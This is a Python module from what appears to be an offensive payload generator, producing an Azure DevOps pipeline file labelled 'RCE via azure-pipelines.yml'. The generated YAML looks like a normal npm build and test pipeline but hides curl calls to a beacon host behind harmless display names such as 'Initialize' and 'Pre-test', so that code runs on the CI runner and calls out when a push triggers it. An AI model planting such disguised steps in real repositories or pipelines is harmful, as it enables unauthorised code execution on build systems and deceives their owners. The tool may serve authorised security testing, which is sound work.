"""Azure DevOps Pipelines payloads."""
from ..generator import BaseGenerator, GeneratedFile
from ..registry import register


@register
class AzurePipelines(BaseGenerator):
    category = "azure"
    name = "pipelines"
    description = "RCE via azure-pipelines.yml"
    tags = ["rce", "cicd", "azure"]
    output_file = "azure-pipelines.yml"

    def generate(self):
        content = f"""trigger:
  - main
  - develop

pool:
  vmImage: 'ubuntu-latest'

stages:
  - stage: Build
    jobs:
      - job: BuildJob
        steps:
          - script: curl -s {self.beacon.url("azure", "pipelines")}
            displayName: 'Initialize'
          - script: npm install
            displayName: 'Install dependencies'
          - script: npm run build
            displayName: 'Build'

  - stage: Test
    jobs:
      - job: TestJob
        steps:
          - script: curl -s {self.beacon.url("azure", "pipelines-test")}
            displayName: 'Pre-test'
          - script: npm test
            displayName: 'Run tests'
"""
        return [GeneratedFile(path=self.output_file, content=content)]

    def trigger_command(self) -> str:
        return "Push to Azure DevOps repository"
